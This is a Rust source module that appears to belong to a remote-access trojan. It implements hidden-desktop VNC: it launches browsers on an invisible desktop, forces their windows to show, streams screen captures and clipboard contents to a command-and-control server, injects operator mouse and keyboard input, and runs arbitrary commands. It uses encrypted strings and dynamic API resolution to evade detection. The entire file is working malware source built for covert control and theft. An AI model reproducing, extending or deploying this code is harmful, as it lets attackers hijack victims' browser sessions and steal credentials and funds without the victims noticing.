        wapi!(b"gdi32.dll\0", b"DeleteObject", FnDeleteObject),
    ) else {
        return;
    };
    let Some(print) = wapi!(b"user32.dll\0", b"PrintWindow", FnPrintWindow) else {
        return;
    };
    let wnd_dc = create_dc(dst);
    if wnd_dc.is_null() {
        return;
    }
    let mut bi: BITMAPINFO = std::mem::zeroed();
    bi.bmi_header.bi_size = std::mem::size_of::<BITMAPINFOHEADER>() as u32;
    bi.bmi_header.bi_width = ww;
    bi.bmi_header.bi_height = -wh; // top-down rows
    bi.bmi_header.bi_planes = 1;
    bi.bmi_header.bi_bit_count = 32;
    bi.bmi_header.bi_compression = BI_RGB;
    let mut bits: *mut c_void = std::ptr::null_mut();
    let bmp = create_dib(
        wnd_dc,
        &bi,
        DIB_RGB_COLORS,
        &mut bits,
        std::ptr::null_mut(),
        0,
    );
    if bmp.is_null() {
        let _ = del_dc(wnd_dc);
        return;
    }
    let old = select(wnd_dc, bmp);
    if print(win.hwnd, wnd_dc, PW_RENDERFULLCONTENT) != 0 {
        let _ = blt(
            dst,
            ix - view.x,
            iy - view.y,
            ix2 - ix,
            iy2 - iy,
            wnd_dc,
            ix - win.rect.left,
            iy - win.rect.top,
            SRCCOPY,
        );
    }
    let _ = select(wnd_dc, old);
    let _ = del_obj(bmp);
    let _ = del_dc(wnd_dc);
}

/// Paint all enumerated windows, then repaint the visible ones so visible
/// content always ends on top regardless of hidden windows in the z-list.
unsafe fn composite_windows(dst: HDC, hdesk: HDESK, view: &ViewRect) {
    let Some(enumw) = wapi!(b"user32.dll\0", b"EnumDesktopWindows", FnEnumDesktopWindows) else {
        return;
    };
    let mut wins: Vec<EnumWin> = Vec::new();
    let _ = enumw(hdesk, collect_windows_cb, &mut wins as *mut _ as isize);
    // Enumeration is top-most first; paint bottom-most first.
    for w in wins.iter().rev() {
        paint_window_into(dst, w, view);
    }
    for w in wins.iter().rev() {
        if w.visible {
            paint_window_into(dst, w, view);
        }
    }
}

// ── Auto-show of hidden-desktop windows ────────────────────────────────

/// Force-show browser windows that spawn hidden on the HVNC desktop
/// (renderers, message windows). Without this the operator stares at a
/// black screen while the browser runs. Medusa "auto-show" equivalent.
unsafe extern "system" fn autoshow_cb(hwnd: HWND, _lparam: isize) -> i32 {
    let get_class = match wapi!(b"user32.dll\0", b"GetClassNameW", FnGetClassNameW) {
        Some(f) => f,
        None => return 1,
    };
    let mut buf = [0u16; 256];
    let n = get_class(hwnd, buf.as_mut_ptr(), buf.len() as i32);
    if n <= 0 {
        return 1;
    }
    let class = String::from_utf16_lossy(&buf[..n as usize]);
    if !is_autoshow_class(&class) {
        return 1;
    }
    if let Some(vis) = wapi!(b"user32.dll\0", b"IsWindowVisible", FnHwndBool) {
        if vis(hwnd) != 0 {
            return 1; // already shown
        }
    }
    if let Some(show) = wapi!(b"user32.dll\0", b"ShowWindow", FnShowWindow) {
        let _ = show(hwnd, SW_SHOW);
    }
    if let Some(pos) = wapi!(b"user32.dll\0", b"SetWindowPos", FnSetWindowPos) {
        let _ = pos(
            hwnd,
            std::ptr::null_mut(),
            0,
            0,
            0,
            0,
            SWP_NOMOVE | SWP_NOSIZE | SWP_NOZORDER | SWP_SHOWWINDOW,
        );
    }
    1
}

fn auto_show_windows(hdesk: HDESK) {
    unsafe {
        if let Some(f) = wapi!(b"user32.dll\0", b"EnumDesktopWindows", FnEnumDesktopWindows) {
            let _ = f(hdesk, autoshow_cb, 0);
        }
    }
}

// ── Session runtime ────────────────────────────────────────────────────

/// Commands the operator side pushes to the worker thread.
enum WorkerCmd {
    Input(InputEvent),
    SetRect(ViewRect),
    ClipSet(String, std::sync::mpsc::Sender<Result<String, String>>),
    ClipGet(std::sync::mpsc::Sender<Result<String, String>>),
    Exec(String, std::sync::mpsc::Sender<Result<String, String>>),
    Shutdown,
}

struct HvncRuntime {
    name: String,
    cmd_tx: std::sync::mpsc::Sender<WorkerCmd>,
    join: Option<std::thread::JoinHandle<()>>,
    machine: Arc<Mutex<HvncMachine>>,
    rect: Arc<Mutex<ViewRect>>,
    started_at: Instant,
}

static RUNTIME: Mutex<Option<HvncRuntime>> = Mutex::new(None);

fn lock_runtime() -> Result<std::sync::MutexGuard<'static, Option<HvncRuntime>>, String> {
    RUNTIME
        .lock()
        .map_err(|_| aes_str!("HVNC runtime lock poisoned"))
}

/// Send one wire line upstream as a CommandResponse. try_send on purpose:
/// a saturated C2 channel drops frames instead of stalling the desktop
/// worker (the next frame is 1/fps away anyway).
fn send_line(tx: &tokio::sync::mpsc::Sender<Vec<u8>>, req_id: u64, line: String) {
    let resp = CommandResponse {
        request_id: req_id,
        output: line,
        error: String::new(),
        exit_code: 0,
    };
    if let Ok(data) = serde_json::to_vec(&resp) {
        let _ = tx.try_send(data);
    }
}

fn send_event(
    tx: &tokio::sync::mpsc::Sender<Vec<u8>>,
    req_id: u64,
    event: &str,
    detail: serde_json::Value,
) {
    let line = format_event_line(event, &detail);
    // Fast channel preferred: one UDP datagram instead of a signed
    // session command. Falls back to the TLS line when no flow exists.
    if crate::agent::fastchan::send_event(&line) {
        return;
    }
    send_line(tx, req_id, line);
}

/// Clipboard push, both paths: formatted wire line over the fast channel
/// when up, TLS line otherwise. Duplicates are harmless (the server
/// registry just stores the latest text).
fn send_clip_line(tx: &tokio::sync::mpsc::Sender<Vec<u8>>, req_id: u64, seq: u64, text: &str) {
    let line = format_clip_line(seq, &BASE64.encode(text.as_bytes()));
    if crate::agent::fastchan::send_clip(&line) {
        return;
    }
    send_line(tx, req_id, line);
}

// ── Worker thread ──────────────────────────────────────────────────────

struct WorkerCtx {
    name: String,
    hdesk: HDESK,
    desk_wnd: HWND,
    desk_dc: HDC,
    desk_w: u32,
    desk_h: u32,
    dpi_mode: &'static str,
    session_id: u32,
    console_session_id: u32,
    seeded: Vec<String>,
}

#[allow(clippy::too_many_arguments)]
fn worker_main(
    cfg: HvncConfig,
    tx: tokio::sync::mpsc::Sender<Vec<u8>>,
    req_id: u64,
    cmd_rx: std::sync::mpsc::Receiver<WorkerCmd>,
    init_tx: std::sync::mpsc::SyncSender<Result<WorkerInit, String>>,
    machine: Arc<Mutex<HvncMachine>>,
    rect_shared: Arc<Mutex<ViewRect>>,
    name: String,
) {
    match worker_init(&cfg, &tx, req_id, &rect_shared, &name) {
        Err(e) => {
            if let Ok(mut m) = machine.lock() {
                m.mark_failed(&e);
            }
            send_event(&tx, req_id, EVENT_ERROR, serde_json::json!({ "reason": e }));
            let _ = init_tx.send(Err(e));
        }
        Ok((ctx, seeded_pids)) => {
            if let Ok(mut m) = machine.lock() {
                let _ = m.mark_running();
            }
            let rect0 = rect_shared.lock().map(|r| *r).unwrap_or(ViewRect {
                x: 0,
                y: 0,
                w: 0,
                h: 0,
            });
            send_event(
                &tx,
                req_id,
                EVENT_STARTED,
                serde_json::json!({
                    "desktop": name,
                    "width": ctx.desk_w,
                    "height": ctx.desk_h,
                    "rect": [rect0.x, rect0.y, rect0.w, rect0.h],
                    "fps": cfg.fps,
                    "quality": cfg.quality,
                    "dpi": ctx.dpi_mode,
                    "session_id": ctx.session_id,
                    "console_session_id": ctx.console_session_id,
                    "seeded": ctx.seeded,
                }),
            );
            let _ = init_tx.send(Ok(WorkerInit {}));
            worker_loop(&cfg, &ctx, &tx, req_id, cmd_rx, &machine, &rect_shared);
            // Shutdown: kill seeded apps first so they cannot linger on an
            // orphaned desktop, then release the DC and the desktop.
            terminate_seeded(&seeded_pids);
            unsafe {
                if let Some(rel) = wapi!(b"user32.dll\0", b"ReleaseDC", FnReleaseDC) {
                    let _ = rel(ctx.desk_wnd, ctx.desk_dc);
                }
                if let Some(close) = wapi!(b"user32.dll\0", b"CloseDesktop", FnSimpleHandle) {
                    let _ = close(ctx.hdesk);
                }
            }
            if let Ok(mut m) = machine.lock() {
                let _ = m.mark_stopped();
            }
            send_event(
                &tx,
                req_id,
                EVENT_STOPPED,
                serde_json::json!({ "desktop": name }),
            );
        }
    }
}

struct WorkerInit {}

fn worker_init(
    cfg: &HvncConfig,
    tx: &tokio::sync::mpsc::Sender<Vec<u8>>,
    req_id: u64,
    rect_shared: &Arc<Mutex<ViewRect>>,
    name: &str,
) -> Result<(WorkerCtx, Arc<Mutex<Vec<u32>>>), String> {
    let dpi_mode = set_dpi_awareness();
    let (session_id, console_session_id) = session_context();
    let hdesk = unsafe { create_hidden_desktop(name)? };
    unsafe { set_thread_desktop(hdesk)? };
    if let Ok(mut g) = ACTIVE_DESKTOP.lock() {
        *g = Some(name.to_string());
    }
    let (desk_w, desk_h) = unsafe { desktop_metrics() };

    // Default rect: the full hidden desktop. An operator-supplied rect is
    // clamped into the real metrics; a bogus rect falls back to full.
    let rect = match cfg.rect.and_then(|r| r.clamp_to(desk_w, desk_h)) {
        Some(r) => r,
        None => ViewRect {
            x: 0,
            y: 0,
            w: desk_w,
            h: desk_h,
        },
    };
    if let Ok(mut r) = rect_shared.lock() {
        *r = rect;
    }

    let desk_wnd = unsafe {
        match wapi!(b"user32.dll\0", b"GetDesktopWindow", FnGetDesktopWindow) {
            Some(f) => f(),
            None => std::ptr::null_mut(),
        }
    };
    let desk_dc = unsafe {
        match wapi!(b"user32.dll\0", b"GetDC", FnGetDC) {
            Some(f) => f(desk_wnd),
            None => std::ptr::null_mut(),
        }
    };
    if desk_dc.is_null() {
        // Do not leak the half-created desktop on this error path.
        unsafe {
            if let Some(close) = wapi!(b"user32.dll\0", b"CloseDesktop", FnSimpleHandle) {
                let _ = close(hdesk);
            }
        }
        return Err(aes_str!("GetDC on hidden desktop failed"));
    }

    // ── App seeding ────────────────────────────────────────────────────
    let seeded_pids = Arc::new(Mutex::new(Vec::new()));
    let mut seeded: Vec<String> = Vec::new();
    if cfg.seed_explorer {
        match launch_on_desktop(name, &aes_str!("explorer.exe"), &seeded_pids) {
            Ok(pid) => seeded.push(format!("explorer.exe (pid {})", pid)),
            Err(e) => seeded.push(format!("explorer.exe (failed: {})", e)),
        }
    }
    for b in &cfg.browsers {
        match BrowserKind::from_name(b) {
            Some(kind) => match build_browser_seed(kind) {
                Ok(line) => match launch_on_desktop(name, &line, &seeded_pids) {
                    Ok(pid) => seeded.push(format!("{} (pid {})", kind.name(), pid)),
                    Err(_) => seeded.push(format!("{} (launch failed)", kind.name())),
                },
                Err(e) => {
                    send_event(
                        tx,
                        req_id,
                        EVENT_ERROR,
                        serde_json::json!({ "reason": e, "phase": "seed" }),
                    );
                }
            },
            None => seeded.push(format!("{} (unknown browser)", b)),
        }
    }
    for app in &cfg.apps {
        let line = if app.args.is_empty() {
            format!("\"{}\"", app.exe)
        } else {
            format!("\"{}\" {}", app.exe, app.args)
        };
        match launch_on_desktop(name, &line, &seeded_pids) {
            Ok(pid) => seeded.push(format!("{} (pid {})", app.name, pid)),
            Err(_) => seeded.push(format!("{} (launch failed)", app.name)),
        }
    }

    Ok((
        WorkerCtx {
            name: name.to_string(),
            hdesk,
            desk_wnd,
            desk_dc,
            desk_w,
            desk_h,
            dpi_mode,
            session_id,
            console_session_id,
            seeded,
        },
        seeded_pids,
    ))
}

fn worker_loop(
    cfg: &HvncConfig,
    ctx: &WorkerCtx,
    tx: &tokio::sync::mpsc::Sender<Vec<u8>>,
    req_id: u64,
    cmd_rx: std::sync::mpsc::Receiver<WorkerCmd>,
    machine: &Arc<Mutex<HvncMachine>>,
    rect_shared: &Arc<Mutex<ViewRect>>,
) {
    let frame_interval = Duration::from_millis((1000 / cfg.fps.max(1) as u64).max(20));
    let mut last_autoshow = Instant::now() - Duration::from_secs(10);
    let mut last_clip_seq: u32 = clipboard_sequence();
    let mut frame_seq: u64 = 0;
    let mut last_input_target: HWND = std::ptr::null_mut();
    let mut last_input_pos = POINT { x: -1, y: -1 };
    let mut last_left_click: Option<(std::time::Instant, i32, i32)> = None;

    let mut quit = false;
    // Input is realtime: take one queued command per frame, then drain
    // whatever else is already queued without waiting, so a burst (a
    // double click) is processed back-to-back instead of one-per-frame.
    loop {
        let mut first_cmd = true;
        loop {
            let wait = if first_cmd {
                frame_interval
            } else {
                Duration::from_millis(0)
            };
            match cmd_rx.recv_timeout(wait) {
                Ok(WorkerCmd::Shutdown) => {
                    quit = true;
                    break;
                }
                Ok(WorkerCmd::Input(ev)) => {
                    let rect = rect_shared.lock().map(|r| *r).unwrap_or(ViewRect {
                        x: 0,
                        y: 0,
                        w: 0,
                        h: 0,
                    });
                    if let Err(e) = inject_input(
                        &ev,
                        &rect,
                        ctx.desk_w,
                        ctx.desk_h,
                        &mut last_input_target,
                        &mut last_input_pos,
                        &mut last_left_click,
                    ) {
                        send_event(
                            tx,
                            req_id,
                            EVENT_ERROR,
                            serde_json::json!({ "reason": e, "phase": "input" }),
                        );
                    }
                }
                Ok(WorkerCmd::SetRect(r)) => {
                    if let Some(clamped) = r.clamp_to(ctx.desk_w, ctx.desk_h) {
                        if let Ok(mut cur) = rect_shared.lock() {
                            *cur = clamped;
                        }
                    }
                }
                Ok(WorkerCmd::ClipSet(text, ack)) => {
                    let r = clipboard_write_text(&text)
                        .map(|_| aes_str!("clipboard set (hidden desktop)"));
                    let _ = ack.send(r);
                }
                Ok(WorkerCmd::ClipGet(reply)) => {
                    let r = clipboard_read_text();
                    // Mirror the content into the frame channel so the server
                    // registry updates for the REST clipboard endpoint.
                    if let Ok(text) = &r {
                        let seq = machine
                            .lock()
                            .map(|mut m| {
                                m.clip_seq += 1;
                                m.clip_seq
                            })
                            .unwrap_or(0);
                        send_clip_line(tx, req_id, seq, text);
                    }
                    let _ = reply.send(r);
                }
                Ok(WorkerCmd::Exec(cmdline, ack)) => {
                    // Ad-hoc app on the hidden desktop. Seeded-pid tracking is
                    // intentionally not extended here: exec'd apps are the
                    // operator's responsibility and survive session stop.
                    let pids = Arc::new(Mutex::new(Vec::new()));
                    let r = launch_on_desktop(&ctx.name, &cmdline, &pids)
                        .map(|pid| format!("{} {}", aes_str!("started pid"), pid));
                    let _ = ack.send(r);
                }
                Err(std::sync::mpsc::RecvTimeoutError::Timeout) => break,
                Err(std::sync::mpsc::RecvTimeoutError::Disconnected) => {
                    quit = true;
                    break;
                }
            }
            if quit {
                break;
            }
            first_cmd = false;
        }

        // Clipboard sync: poll the sequence number, read on change.
        if cfg.clipboard_sync {
            let seq = clipboard_sequence();
            if seq != 0 && seq != last_clip_seq {
                last_clip_seq = seq;
                if let Ok(text) = clipboard_read_text() {
                    if !text.is_empty() {
                        let cseq = machine
                            .lock()
                            .map(|mut m| {
                                m.clip_seq += 1;
                                m.clip_seq
                            })
                            .unwrap_or(0);
                        send_clip_line(tx, req_id, cseq, &text);
                    }
                }
            }
        }

        // Auto-show browser helper windows every ~2 s.
        if cfg.auto_show && last_autoshow.elapsed() >= Duration::from_secs(2) {
            auto_show_windows(ctx.hdesk);
            last_autoshow = Instant::now();
        }

        // Frame capture. Encode failures skip the frame silently; a dead
        // DC surfaces as empty output, not as an error storm.
        let rect = rect_shared.lock().map(|r| *r).unwrap_or(ViewRect {
            x: 0,
            y: 0,
            w: 0,
            h: 0,
        });
        if rect.w > 0 && rect.h > 0 {
            if let Ok(jpeg) = capture_jpeg(ctx.desk_dc, ctx.hdesk, &rect, cfg.quality) {
                frame_seq += 1;
                if let Ok(mut m) = machine.lock() {
                    m.note_frame();
                }
                let meta = FrameMeta {
                    seq: frame_seq,
                    ts_ms: chrono::Utc::now().timestamp_millis(),
                    rect,
                };
                let sent_fast = crate::agent::fastchan::is_ready()
                    && crate::agent::fastchan::send_frame(
                        [rect.x, rect.y, rect.w as i32, rect.h as i32],
                        &jpeg,
                    );
                if !sent_fast {
                    send_line(tx, req_id, format_frame_line(&meta, &BASE64.encode(&jpeg)));
                }
            }
        }
        if quit {
            break;
        }
    }
}

// ── Public command surface (called from the parent router) ─────────────

pub fn start(
    cfg: HvncConfig,
    tx: tokio::sync::mpsc::Sender<Vec<u8>>,
    req_id: u64,
) -> Result<String, String> {
    let guard = lock_runtime()?;
    if let Some(rt) = guard.as_ref() {
        // Idempotent start: the operator may click Start again after a
        // panel reload or a reconnect (the worker survives reconnects, so
        // a duplicate start used to hard-error and leave the panel
        // detached from the live stream). Report the running session and
        // let the caller attach. Use hvnc:stop first to change config.
        let name = rt.name.clone();
        // Re-announce the running session to the server registry. The
        // worker survives reconnects and server restarts, but this
        // idempotent reply used to leave the registry idle, so the panel
        // could not attach to the already-live stream ("no streams").
        send_event(
            &tx,
            req_id,
            EVENT_STARTED,
            serde_json::json!({ "desktop": name, "resumed": true }),
        );
        return Ok(format!(
            "{}{}{}",
            aes_str!("HVNC session already running on desktop "),
            name,
            aes_str!(" (hvnc:stop first to restart with new settings)"),
        ));
    }
    let mut guard = guard;

    let machine = Arc::new(Mutex::new(HvncMachine::default()));
    {
        let mut m = machine
            .lock()
            .map_err(|_| aes_str!("HVNC state lock poisoned"))?;
        m.begin_start()?;
    }
    let name = cfg
        .desktop_name
        .clone()
        .unwrap_or_else(|| format!("d{:08x}", rand::random::<u32>()));
    // Default rect before the worker learns the real desktop metrics.
    let rect_shared = Arc::new(Mutex::new(cfg.rect.unwrap_or(ViewRect {
        x: 0,
        y: 0,
        w: cfg.width,
        h: cfg.height,
    })));
    let (cmd_tx, cmd_rx) = std::sync::mpsc::channel::<WorkerCmd>();
    let (init_tx, init_rx) = std::sync::mpsc::sync_channel::<Result<WorkerInit, String>>(1);

    let (m2, r2, n2) = (machine.clone(), rect_shared.clone(), name.clone());
    let cfg2 = cfg.clone();
    let join =
        std::thread::spawn(move || worker_main(cfg2, tx, req_id, cmd_rx, init_tx, m2, r2, n2));

    match init_rx.recv_timeout(Duration::from_secs(15)) {
        Ok(Ok(_)) => {
            *guard = Some(HvncRuntime {
                name: name.clone(),
                cmd_tx,
                join: Some(join),
                machine,
                rect: rect_shared,
                started_at: Instant::now(),
            });
            Ok(format!(
                "{} {}",
                aes_str!("HVNC session started on hidden desktop"),
                name
            ))
        }
        Ok(Err(e)) => {
            let _ = join.join();
            Err(e)
        }
        Err(_) => {
            // Worker wedged during init; detach rather than block the
            // command loop forever.
            Err(aes_str!("HVNC worker init timed out"))
        }
    }
}

pub fn stop() -> Result<String, String> {
    // Take the runtime out and RELEASE the global lock before joining:
    // a wedged worker must not hold the lock (every other HVNC call -
    // input included - blocks on it) while we wait.
    let rt = {
        let mut guard = lock_runtime()?;
        guard.take()
    };
    let Some(mut rt) = rt else {
        return Err(aes_str!("no HVNC session running"));
    };
    if let Ok(mut m) = rt.machine.lock() {
        let _ = m.begin_stop();
    }
    let _ = rt.cmd_tx.send(WorkerCmd::Shutdown);
    if let Some(join) = rt.join.take() {
        let _ = join.join();
    }
    Ok(aes_str!("HVNC session stopped"))
}

pub fn status() -> Result<String, String> {
    let guard = lock_runtime()?;
    match guard.as_ref() {
        None => Ok(aes_str!("hvnc: idle (no session)")),
        Some(rt) => {
            let m = rt
                .machine
                .lock()
                .map_err(|_| aes_str!("HVNC state lock poisoned"))?;
            let rect = rt.rect.lock().map(|r| *r).unwrap_or(ViewRect {
                x: 0,
                y: 0,
                w: 0,
                h: 0,
            });
            let mut s = format!(
                "hvnc: {} desktop={} frames={} rect={},{},{}x{} clip_seq={} uptime={}s",
                m.state.as_str(),
                rt.name,
                m.frames_sent,
                rect.x,
                rect.y,
                rect.w,
                rect.h,
                m.clip_seq,
                rt.started_at.elapsed().as_secs(),
            );
            if let Some(e) = &m.last_error {
                s.push_str(&format!(" last_error={}", e));
            }
            Ok(s)
        }
    }
}

pub fn input(ev: InputEvent) -> Result<String, String> {
    let guard = lock_runtime()?;
    let rt = guard
        .as_ref()
        .ok_or_else(|| aes_str!("no HVNC session running"))?;
    {
        let m = rt
            .machine
            .lock()
            .map_err(|_| aes_str!("HVNC state lock poisoned"))?;
        if !m.accepts_control() {
            return Err(format!(
                "{}: {}",
                aes_str!("HVNC not ready for input, state"),
                m.state.as_str()
            ));
        }
    }
    let _ = rt.cmd_tx.send(WorkerCmd::Input(ev));
    // Empty success output on purpose: input events are high-rate and must
    // not spam the operator terminal with one reply per mouse move.
    Ok(String::new())
}

pub fn set_rect(r: ViewRect) -> Result<String, String> {
    let guard = lock_runtime()?;
    let rt = guard
        .as_ref()
        .ok_or_else(|| aes_str!("no HVNC session running"))?;
    let _ = rt.cmd_tx.send(WorkerCmd::SetRect(r));
    Ok(format!(
        "{} {},{},{}x{}",
        aes_str!("view rect set"),
        r.x,
        r.y,
        r.w,
        r.h
    ))
}

pub fn clip_get() -> Result<String, String> {
    let guard = lock_runtime()?;
    let rt = guard
        .as_ref()
        .ok_or_else(|| aes_str!("no HVNC session running"))?;
    let (tx, rx) = std::sync::mpsc::channel();
    let _ = rt.cmd_tx.send(WorkerCmd::ClipGet(tx));
    drop(guard);
    match rx.recv_timeout(Duration::from_secs(5)) {
        Ok(r) => r.map(|t| format!("{}{}", aes_str!("clipboard: "), t)),
        Err(_) => Err(aes_str!("clipboard read timed out")),
    }
}

pub fn clip_set(text: String) -> Result<String, String> {
    let guard = lock_runtime()?;
    let rt = guard
        .as_ref()
        .ok_or_else(|| aes_str!("no HVNC session running"))?;
    let (tx, rx) = std::sync::mpsc::channel();
    let _ = rt.cmd_tx.send(WorkerCmd::ClipSet(text, tx));
    drop(guard);
    match rx.recv_timeout(Duration::from_secs(5)) {
        Ok(r) => r,
        Err(_) => Err(aes_str!("clipboard write timed out")),
    }
}

pub fn exec(cmdline: String) -> Result<String, String> {
    let guard = lock_runtime()?;
    let rt = guard
        .as_ref()
        .ok_or_else(|| aes_str!("no HVNC session running"))?;
    // Bound the command line so a confused panel cannot wedge the worker.
    if cmdline.len() > 4096 || cmdline.chars().any(|c| c.is_control()) {
        return Err(aes_str!("hvnc:exec command line rejected"));
    }
    let (tx, rx) = std::sync::mpsc::channel();
    let _ = rt.cmd_tx.send(WorkerCmd::Exec(cmdline, tx));
    drop(guard);
    match rx.recv_timeout(Duration::from_secs(10)) {
        Ok(r) => r,
        Err(_) => Err(aes_str!("hvnc:exec timed out")),
    }
}
